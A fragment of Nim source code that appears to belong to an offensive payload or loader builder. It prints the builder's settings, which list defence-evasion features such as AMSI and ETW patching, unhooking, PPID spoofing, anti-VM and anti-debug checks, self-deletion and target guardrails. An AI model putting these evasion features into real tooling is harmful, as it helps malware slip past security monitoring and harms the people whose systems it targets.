    echo &"  Enum UI languages: {config.enumUILanguages}"
    echo &"  Timer callback: {config.timerCallback}"
    echo &"  Wipe headers: {config.wipeHeaders}"
    echo &"  Self-delete: {config.selfDelete}"
    echo &"  RWX hunting: {config.rwxHunt}"
    if config.rwxHunt:
      echo &"    Target process: {rwxTargetProcess}"
    if config.ppidParent != "": echo &"  PPID spoof: {config.ppidParent}"
    if config.blockNonMs: echo "  Block non-MS DLLs: true"
    echo &"  CoE wrapper: {config.coeWrapper}"
    echo &"  Debug mode: {config.debug}"
    echo &"  AMSI patching: {config.amsiPatch}"
    echo &"  ETW patching: {config.etwPatch}"
    echo &"  ETW full patch: {config.etwFullPatch}"
    echo &"  ETW TI disable: {config.etwTiDisable}"
    echo &"  Trace blind: {config.traceBlind}"
    echo &"  API hammering: {config.apiHammer}"
    echo &"  Unhooking: {config.unhook}"
    echo &"  Anti-debug: {config.antiDebug}"
    echo &"  Anti-VM: {config.antiVM}"
    if config.domain != "" or config.username != "" or config.hostname != "":
      echo "  Guardrails: enabled"
      if config.domain != "": echo &"    Domain: {config.domain}"
      if config.username != "": echo &"    Username: {config.username}"
      if config.hostname != "": echo &"    Hostname: {config.hostname}"
    if config.killDate != "": echo &"  Kill date: {config.killDate}"

#═══════════════════════════════════════════════════════════════
